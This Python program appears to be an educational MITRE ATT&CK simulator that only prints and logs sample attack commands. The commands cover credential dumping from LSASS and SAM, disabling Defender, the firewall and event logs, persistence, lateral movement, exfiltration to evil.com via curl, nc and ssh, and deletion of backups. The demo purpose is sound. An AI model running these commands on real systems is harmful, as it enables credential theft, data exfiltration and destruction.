import os
import time
import sys
import datetime
import json
import random
import socket
import logging
import platform
import subprocess
import base64
import uuid
from typing import Dict, List, Optional
import threading
import queue

# Configure logging with more detailed format
logging.basicConfig(
    filename='attack_simulation.log',
    level=logging.INFO,
    format='%(asctime)s - %(levelname)s - [%(uuid)s] - %(message)s',
    datefmt='%Y-%m-%d %H:%M:%S'
)

class MITREMetadata:
    """MITRE ATT&CK technique metadata"""
    def __init__(self, technique_id: str, name: str, tactic: str, description: str):
        self.technique_id = technique_id
        self.name = name
        self.tactic = tactic
        self.description = description

class SimulationContext:
    """Context manager for simulations"""
    def __init__(self, simulator: 'AttackSimulator', technique: MITREMetadata):
        self.simulator = simulator
        self.technique = technique
        self.start_time = None
        self.simulation_id = str(uuid.uuid4())

    def __enter__(self):
        self.start_time = datetime.datetime.now()
        print(f"\n[+] Starting {self.technique.name} ({self.technique.technique_id})")
        print(f"[+] Tactic: {self.technique.tactic}")
        print(f"[+] Description: {self.technique.description}")
        return self

    def __exit__(self, exc_type, exc_val, exc_tb):
        duration = datetime.datetime.now() - self.start_time
        self.simulator.log_simulation(
            self.technique.name,
            {
                "technique_id": self.technique.technique_id,
                "tactic": self.technique.tactic,
                "duration": str(duration),
                "simulation_id": self.simulation_id,
                "success": exc_type is None
            }
        )

class AttackSimulator:
    def __init__(self):
        self.simulation_history: List[Dict] = []
        self.event_queue = queue.Queue()
        self.running = True
        self.start_event_processor()

    def start_event_processor(self):
        """Start background event processor thread"""
        def process_events():
            while self.running:
                try:
                    event = self.event_queue.get(timeout=1)
                    self._process_event(event)
                    self.event_queue.task_done()
                except queue.Empty:
                    continue

        self.event_thread = threading.Thread(target=process_events, daemon=True)
        self.event_thread.start()

    def _process_event(self, event: Dict):
        """Process simulation events in background"""
        extra = {'uuid': event.get('simulation_id', 'N/A')}
        logging.info(f"Event: {event['type']} - {event['details']}", extra=extra)

    def queue_event(self, event_type: str, details: str, simulation_id: str):
        """Queue an event for processing"""
        self.event_queue.put({
            'type': event_type,
            'details': details,
            'simulation_id': simulation_id,
            'timestamp': datetime.datetime.now().isoformat()
        })

    def log_simulation(self, technique_name: str, details: Dict):
        """Log simulation details with enhanced metadata"""
        timestamp = datetime.datetime.now().isoformat()
        log_entry = {
            "timestamp": timestamp,
            "technique": technique_name,
            "details": details,
            "system_info": {
                "platform": platform.system(),
                "release": platform.release(),
                "version": platform.version()
            }
        }
        self.simulation_history.append(log_entry)
        extra = {'uuid': details.get('simulation_id', 'N/A')}
        logging.info(f"Simulated {technique_name}: {json.dumps(details)}", extra=extra)

    def simulate_powershell_execution(self):
        """T1059.001 - Command and Scripting Interpreter: PowerShell"""
        metadata = MITREMetadata(
            "T1059.001",
            "PowerShell Execution",
            "Execution",
            "Adversaries may abuse PowerShell commands and scripts for execution."
        )
        
        with SimulationContext(self, metadata) as ctx:
            commands = [
                ("Get-Process | Where-Object {$_.CPU -gt 10}", "Process enumeration"),
                ("Get-Service | Where-Object {$_.Status -eq 'Running'}", "Service enumeration"),
                ("Get-ChildItem -Path C:\\Windows\\System32 -Recurse -Include *.dll", "DLL enumeration"),
                ("Get-NetTCPConnection | Where-Object {$_.State -eq 'Established'}", "Network connection enumeration"),
                ("Invoke-WmiMethod -Class Win32_Process -Name Create", "WMI process creation"),
                ("New-Item -Path 'HKCU:\\Software\\SimulatedKey' -Force", "Registry modification")
            ]
            
            for cmd, description in commands:
                print(f"\n[>] {description}")
                print(f"    {cmd}")
                self.queue_event("powershell_execution", description, ctx.simulation_id)
                time.sleep(0.5)

    def simulate_credential_access(self):
        """T1003 - OS Credential Dumping"""
        metadata = MITREMetadata(
            "T1003",
            "OS Credential Dumping",
            "Credential Access",
            "Adversaries may attempt to dump credentials to obtain account login information."
        )
        
        with SimulationContext(self, metadata) as ctx:
            techniques = [
                ("LSASS Memory", "procdump.exe -ma lsass.exe lsass.dmp"),
                ("Registry Hives", "reg.exe save HKLM\\SAM sam.save"),
                ("Security Account Manager", "reg.exe save HKLM\\SECURITY security.save"),
                ("NTDS.dit", "vssadmin.exe create shadow /for=C:"),
                ("Cached Credentials", "cmdkey /list"),
                ("Memory Dump", "tasklist /FI \"IMAGENAME eq lsass.exe\"")
            ]
            
            for technique, cmd in techniques:
                print(f"\n[>] Simulating {technique} extraction:")
                print(f"    {cmd}")
                self.queue_event("credential_access", f"Simulated {technique}", ctx.simulation_id)
                time.sleep(0.5)

    def simulate_defense_evasion(self):
        """T1562 - Impair Defenses"""
        metadata = MITREMetadata(
            "T1562",
            "Impair Defenses",
            "Defense Evasion",
            "Adversaries may attempt to impair security tools and monitoring functionality."
        )
        
        with SimulationContext(self, metadata) as ctx:
            techniques = [
                ("Disable Windows Defender", "Set-MpPreference -DisableRealtimeMonitoring $true"),
                ("Clear Event Logs", "wevtutil cl System"),
                ("Disable Firewall", "netsh advfirewall set allprofiles state off"),
                ("Modify Registry Auditing", "auditpol /set /category:\"System\" /success:disable /failure:disable"),
                ("Delete Shadow Copies", "vssadmin delete shadows /all"),
                ("Disable Task Manager", "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System /v DisableTaskMgr /t REG_DWORD /d 1 /f")
            ]
            
            for description, cmd in techniques:
                print(f"\n[>] Simulating {description}:")
                print(f"    {cmd}")
                self.queue_event("defense_evasion", description, ctx.simulation_id)
                time.sleep(0.5)

    def simulate_persistence(self):
        """T1547 - Boot or Logon Autostart Execution"""
        metadata = MITREMetadata(
            "T1547",
            "Boot or Logon Autostart Execution",
            "Persistence",
            "Adversaries may configure system settings to automatically execute a program during system boot or logon."
        )
        
        with SimulationContext(self, metadata) as ctx:
            techniques = [
                ("Registry Run Key", "REG ADD HKCU\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run"),
                ("Startup Folder", "copy payload.exe C:\\Users\\%username%\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\"),
                ("Scheduled Task", "schtasks /create /tn UpdateTask /tr c:\\windows\\system32\\cmd.exe /sc onlogon"),
                ("WMI Event Subscription", "wmic /namespace:\\\\root\\subscription PATH __EventFilter"),
                ("Service Creation", "sc create TestService binpath= cmd.exe"),
                ("COM Object Hijacking", "reg add HKCU\\Software\\Classes\\CLSID\\{00000000-0000-0000-0000-000000000000}")
            ]
            
            for technique, cmd in techniques:
                print(f"\n[>] Simulating {technique}:")
                print(f"    {cmd}")
                self.queue_event("persistence", technique, ctx.simulation_id)
                time.sleep(0.5)

    def simulate_lateral_movement(self):
        """T1021 - Remote Services"""
        metadata = MITREMetadata(
            "T1021",
            "Remote Services",
            "Lateral Movement",
            "Adversaries may use valid accounts to log into remote systems using remote services."
        )
        
        with SimulationContext(self, metadata) as ctx:
            techniques = [
                ("PsExec", "psexec \\\\target-pc -s cmd.exe"),
                ("WMI", "wmic /node:target-pc process call create \"cmd.exe /c echo hello\""),
                ("Remote Desktop", "mstsc.exe /v:target-pc"),
                ("SMB Admin Share", "net use \\\\target-pc\\admin$"),
                ("PowerShell Remoting", "Enter-PSSession -ComputerName target-pc"),
                ("DCOM", "wmic /node:target-pc process call create")
            ]
            
            for technique, cmd in techniques:
                print(f"\n[>] Simulating {technique}:")
                print(f"    {cmd}")
                self.queue_event("lateral_movement", technique, ctx.simulation_id)
                time.sleep(0.5)

    def simulate_exfiltration(self):
        """T1048 - Exfiltration Over Alternative Protocol"""
        metadata = MITREMetadata(
            "T1048",
            "Exfiltration Over Alternative Protocol",
            "Exfiltration",
            "Adversaries may steal data by exfiltrating it over an alternative protocol."
        )
        
        with SimulationContext(self, metadata) as ctx:
            techniques = [
                ("DNS Tunneling", "data.exe -encode sensitive.doc | nslookup -type=TXT"),
                ("ICMP Tunneling", "ping -l 1337 evil.com"),
                ("HTTP POST", "curl -X POST https://evil.com/exfil -d @sensitive.doc"),
                ("FTP Upload", "ftp -u ftp://evil.com sensitive.doc"),
                ("SSH Tunneling", "ssh -R 12345:localhost:3389 evil.com"),
                ("Custom TCP", "nc evil.com 1337 < sensitive.doc")
            ]
            
            for technique, cmd in techniques:
                print(f"\n[>] Simulating {technique}:")
                print(f"    {cmd}")
                self.queue_event("exfiltration", technique, ctx.simulation_id)
                time.sleep(0.5)

    def simulate_impact(self):
        """T1486 - Data Encrypted for Impact"""
        metadata = MITREMetadata(
            "T1486",
            "Data Encrypted for Impact",
            "Impact",
            "Adversaries may encrypt data on target systems or on large numbers of systems in a network to interrupt availability to system and network resources."
        )
        
        with SimulationContext(self, metadata) as ctx:
            techniques = [
                ("File Encryption", "cipher /E /S:C:\\Important-Files"),
                ("Shadow Copy Deletion", "vssadmin delete shadows /all /quiet"),
                ("System Backup Deletion", "wbadmin delete catalog -quiet"),
                ("Boot Configuration Modification", "bcdedit /set {default} bootstatuspolicy ignoreallfailures"),
                ("Critical Service Stopping", "net stop \"Windows Time\""),
                ("Registry Backup Prevention", "reg add \"HKLM\\System\\CurrentControlSet\\Control\\BackupRestore\" /v DisableBackup /t REG_DWORD /d 1")
            ]
            
            for technique, cmd in techniques:
                print(f"\n[>] Simulating {technique}:")
                print(f"    {cmd}")
                self.queue_event("impact", technique, ctx.simulation_id)
                time.sleep(0.5)

    def view_simulation_history(self):
        """Display detailed simulation history"""
        if not self.simulation_history:
            print("\n❌ No simulations have been run yet.")
            return
            
        print("\n📊 === Simulation History ===")
        for entry in self.simulation_history:
            print("\n" + "="*50)
            print(f"🕒 Timestamp: {entry['timestamp']}")
            print(f"🎯 Technique: {entry['technique']}")
            print("\n📝 Details:")
            for key, value in entry['details'].items():
                print(f"  • {key}: {value}")
            print("\n🖥️ System Info:")
            for key, value in entry['system_info'].items():
                print(f"  • {key}: {value}")

    def export_report(self):
        """Export simulation history to a detailed HTML report"""
        if not self.simulation_history:
            print("\n❌ No simulations to export.")
            return

        report = """
        <html>
        <head>
            <style>
                body { font-family: Arial, sans-serif; margin: 20px; }
                .simulation { border: 1px solid #ddd; margin: 10px 0; padding: 15px; border-radius: 5px; }
                .timestamp { color: #666; }
                .technique { font-weight: bold; color: #2c3e50; }
                .details { margin-left: 20px; }
                h1 { color: #2c3e50; }
                .system-info { background: #f8f9fa; padding: 10px; border-radius: 5px; }
            </style>
        </head>
        <body>
            <h1>🎯 MITRE ATT&CK Simulation Report</h1>
        """

        for entry in self.simulation_history:
            report += f"""
            <div class="simulation">
                <div class="timestamp">🕒 {entry['timestamp']}</div>
                <div class="technique">🎯 {entry['technique']}</div>
                <div class="details">
                    <h3>📝 Details:</h3>
                    <ul>
            """
            
            for key, value in entry['details'].items():
                report += f"<li><strong>{key}:</strong> {value}</li>"
            
            report += """
                    </ul>
                    <div class="system-info">
                        <h3>🖥️ System Information:</h3>
                        <ul>
            """
            
            for key, value in entry['system_info'].items():
                report += f"<li><strong>{key}:</strong> {value}</li>"
            
            report += """
                        </ul>
                    </div>
                </div>
            </div>
            """

        report += """
        </body>
        </html>
        """

        with open('simulation_report.html', 'w') as f:
            f.write(report)
        print("\n✅ Report exported to simulation_report.html")

def main():
    simulator = AttackSimulator()
    techniques = [
        ("Simulate PowerShell Execution", simulator.simulate_powershell_execution),
        ("Simulate Credential Access", simulator.simulate_credential_access),
        ("Simulate Defense Evasion", simulator.simulate_defense_evasion),
        ("Simulate Persistence", simulator.simulate_persistence),
        ("Simulate Lateral Movement", simulator.simulate_lateral_movement),
        ("Simulate Exfiltration", simulator.simulate_exfiltration),
        ("Simulate Impact", simulator.simulate_impact),
        ("View Simulation History", simulator.view_simulation_history),
        ("Export HTML Report", simulator.export_report),
        ("Exit", None)
    ]
    
    while True:
        print("\n🎯 MITRE ATT&CK Technique Simulator")
        print("=" * 40)
        for i, (name, _) in enumerate(techniques):
            print(f"{i+1}. {name}")
        try:
            choice = int(input("\nSelect a technique to simulate (1-{0}): ".format(len(techniques))))
            if choice < 1 or choice > len(techniques):
                print("❌ Invalid choice. Try again.")
                continue
        except ValueError:
            print("❌ Invalid input. Enter a number.")
            continue
            
        if techniques[choice-1][1] is None:
            print("\n👋 Exiting simulator. Check attack_simulation.log for detailed logs.")
            simulator.running = False
            break
            
        print()
        techniques[choice-1][1]()
        print("\n✅ --- Simulation Complete ---")
        time.sleep(1)

if __name__ == "__main__":
    main() 